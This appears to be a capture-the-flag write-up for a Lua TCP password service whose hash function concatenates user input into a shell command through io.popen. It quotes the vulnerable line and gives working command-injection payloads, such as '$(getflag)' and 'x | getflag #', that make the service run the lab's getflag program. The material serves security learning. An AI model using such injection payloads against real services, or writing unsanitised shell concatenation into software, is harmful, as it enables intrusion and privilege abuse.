### What it does

The script sets up a **TCP server** on `127.0.0.1:5151`. When you connect to it:

1. It sends you a `Password:` prompt.
2. It reads your input.
3. It **hashes** your input using SHA-1 (via a shell command).
4. It compares the result to a hardcoded hash: `f05d1d066fb246efe0c6f7d095f909a7a0cf34a0`.
5. If they match → you get the success message.

---

### Vulnerability — Command Injection (the deeper flaw)

The `hash()` function contains a critical security flaw:

```lua
prog = io.popen("echo "..pass.." | sha1sum", "r")
```

The user's input (`pass`) is **directly concatenated into a shell command** with no sanitization. This means instead of a password, you can send shell commands.

For example, sending:
```
anything | getflag #
```

Gets interpreted by the shell as:
```bash
echo anything | getflag # | sha1sum
```

The `#` comments out the rest of the line, and `getflag` runs in the context of the script's user — which is `flag`-level, giving you the token directly.

---

### Command Injection (gets the token)

```bash
nc 127.0.0.1 5151
```

When prompted for a password, send:

```
$(getflag) >> /tmp/flag
```

or alternatively:

```
anything | getflag > /tmp/flag #
```

#### How it works

The Lua script builds this shell command:

```bash
echo $(getflag) | sha1sum
```

The shell evaluates `$(getflag)` first, which runs `getflag` as the script's privileged user and injects its output into the `echo` command. The token appears in the output.

> You may need to try a few injection formats depending on how the shell handles the input. Common payloads:
> - `$(getflag)`
> - `` `getflag` ``
> - `x | getflag #`

---
